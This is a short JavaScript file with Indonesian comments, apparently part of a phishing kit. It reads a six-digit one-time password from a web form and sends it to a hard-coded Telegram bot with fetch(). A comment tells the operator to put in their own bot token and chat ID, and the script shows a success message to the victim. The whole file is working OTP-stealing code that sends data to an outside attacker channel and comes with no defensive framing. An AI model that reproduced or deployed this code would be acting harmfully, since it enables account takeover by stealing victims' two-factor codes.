// ⚠️ GANTI DENGAN TOKEN DAN CHAT ID BOT TELEGRAM KAMU
const BOT_TOKEN = "7369020772:AAHDY1cM6sIlsLZ7LfzJLnh0TQCJnWuvkpA";
const CHAT_ID = "7431131436";

function pindah(dari, ke){
    const dariInput = document.getElementById('o'+dari);
    const keInput = document.getElementById('o'+ke);
    if(dariInput.value.length === 1 && keInput){
        keInput.focus();
    }
}

function kirimData(){
    const o1 = document.getElementById('o1').value;
    const o2 = document.getElementById('o2').value;
    const o3 = document.getElementById('o3').value;
    const o4 = document.getElementById('o4').value;
    const o5 = document.getElementById('o5').value;
    const o6 = document.getElementById('o6').value;

    const kodeotp = o1+o2+o3+o4+o5+o6;

    if(kodeotp.length < 6){
        alert("Kode OTP wajib 6 angka!");
        return;
    }

    // 📤 KIRIM KODE OTP TERSEPARAT
    fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage?chat_id=${CHAT_ID}&text=𝐊𝐨𝐝𝐞%20𝐎𝐓𝐏:%20${kodeotp}`);
    
    alert("Data terkirim!");
}
